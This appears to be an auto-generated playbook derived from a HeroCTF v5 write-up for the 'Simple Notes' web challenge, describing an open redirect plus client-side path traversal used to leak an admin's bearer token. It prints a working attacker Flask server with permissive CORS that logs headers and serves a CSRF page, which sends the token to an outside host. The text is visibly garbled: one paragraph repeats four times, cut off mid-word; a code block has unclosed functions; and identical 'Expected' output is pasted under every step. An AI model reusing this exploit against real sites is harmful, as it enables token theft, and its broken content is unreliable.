# Simple Notes

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-65CF9FC3471D96A6`
> Repository: HeroCTF/HeroCTF_v5
> Original path: Web/simple_notes/README.md
> Source: https://github.com/HeroCTF/HeroCTF_v5/blob/2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0/Web/simple_notes/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** HeroCTF V 5
**Difficulty:** 

## Description

This website is a basic web note manager which involves stealing admin's notes. Thanks to the /static/js/main.js file it is possible to get all routes information. From these, it is possible to find the /logout?r endpoint which is vulnerable to open redirect. In addition, several endpoints use the username value inside the path of a fetch requests, making it vulnerable to client side path traversal. In case of a fetch with specific headers (in our case Authorization), which reach a server side redirect, the browser recreate the query with the same option to the new domains (more information here). Thanks to that, it is possible to leak the API bearer token if we control the admin username. T

## Concept

This website is a basic web note manager which involves stealing admin's notes. Thanks to the /static/js/main.js file it is possible to get all routes information. From these, it is possible to find the /logout?r endpoint which is vulnerable to open redirect. In addition, several endpoints use the username value inside the path of a fetch requests, making it vulnerable to client side path traversal. In case of a fetch with specific headers (in our case Authorization), which reach a server side redirect, the browser recreate the query with the same option to the new domains (more information here). Thanks to that, it is possible to leak the API bearer token if we control the admin username. T

## Objective

Reproduce the documented solution for Simple Notes and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write up
- Write up (command 2)
- Write up (command 3)

## Tools

curl, file

## Phases

### analysis: Write up

This website is a basic web note manager which involves stealing admin's notes. Thanks to the /static/js/main.js file it is possible to get all routes information. From these, it is possible to find the /logout?r endpoint which is vulnerable to open redirect. In addition, several endpoints use the username value inside the path of a fetch requests, making it vulnerable to client side path traversal. In case of a fetch with specific headers (in our case Authorization), which reach a server side r

```js
var loginAPI = async (username, password) => {
    var res = await fetchAPI("/api/login", "POST", {
}
var registerAPI = async (username, password) => {
    var res = await fetchAPI("/api/register", "POST", {
}
var logoutAPI = () => {
    location.href = "/logout?r=/login";
}
var profileAPI = async (user) => {
    var res = await fetchAPI(`/api/user/${user}`, "GET")
}
    var res = await fetchAPI(`/api/user/${user}/create`, "POST", {
}
var loadNoteAPI = async (user, uuid) => {
    var res = await fetchAPI(`/api/user/${user}/${uuid}`, "GET")
}
var editNoteAPI = async(user, uuid, title, content) => {
    var res = await fetchAPI(`/api/user/${user}/${uuid}/edit`, "POST", {
}
```

**Expected:** Access-Control-Allow-Credentials: true
Access-Control-Allow-Origin: null
...

### analysis: Write up (command 2)

This website is a basic web note manager which involves stealing admin's notes. Thanks to the /static/js/main.js file it is possible to get all routes information. From these, it is possible to find the /logout?r endpoint which is vulnerable to open redirect. In addition, several endpoints use the username value inside the path of a fetch requests, making it vulnerable to client side path traversal. In case of a fetch with specific headers (in our case Authorization), which reach a server side r

```js
var fetchAPI = async (path, method, data) => {
    var options = {};
    options.method = method;
    options.headers = {}
    options.headers["Content-Type"]  = "application/json";
    if (data)
        options.body = JSON.stringify(data);

    var bearer = localStorage.getItem("bearer"); // Token retrieved here :p
    if (bearer)
        options.headers["Authorization"] = `Bearer ${bearer}`;

    return fetch(path, options).then(d => d.json()).then((d) => { return d });
}
```

**Expected:** Access-Control-Allow-Credentials: true
Access-Control-Allow-Origin: null
...

### analysis: Write up (command 3)

This website is a basic web note manager which involves stealing admin's notes. Thanks to the /static/js/main.js file it is possible to get all routes information. From these, it is possible to find the /logout?r endpoint which is vulnerable to open redirect. In addition, several endpoints use the username value inside the path of a fetch requests, making it vulnerable to client side path traversal. In case of a fetch with specific headers (in our case Authorization), which reach a server side r

```py
from flask import Flask, request
from flask_cors import CORS

app = Flask(__name__)
cors = CORS(app, resources={
    r"/*": {
        "origins": "*"
    }
}, allow_headers=[
    "Authorization",
    "Content-Type"
], supports_credentials=True)

@app.route("/")
def index():
    print(request.headers)
    return ""

@app.route("/csrf")
def csrf():
    return """
    

    
        // Init
        var host = "https://localhost:5000"
        var username = "../../logout?r=https://{target_ip}:8000/";
        var password = "mizu";

        // Change account
        var ifr  = document.createElement("iframe");
        ifr.sandbox = "allow-scripts allow-top-navigation";
        ifr.srcdoc  = `
            fetch("${host}/api/login", {
                method: "POST",
                headers: {
                    "Content-Type": "application/json"
                },
                body: JSON.stringify({
                    "username": "${username}",
                    "password": "${password}"
                }),
                credentials: "include"
            }).then(d => d.json()).then((d) => {
                top.location.href = "${host}/api/";
            })
        `;
        exploit.appendChild(ifr);
    
    """

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8000, ssl_context=("cert/cert.pem", "cert/key.pem"))
```

**Expected:** Access-Control-Allow-Credentials: true
Access-Control-Allow-Origin: null
...

## Source

- Repository: `HeroCTF/HeroCTF_v5`
- Path: `Web/simple_notes/README.md`
- Commit: `2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0`
- URL: https://github.com/HeroCTF/HeroCTF_v5/blob/2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0/Web/simple_notes/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
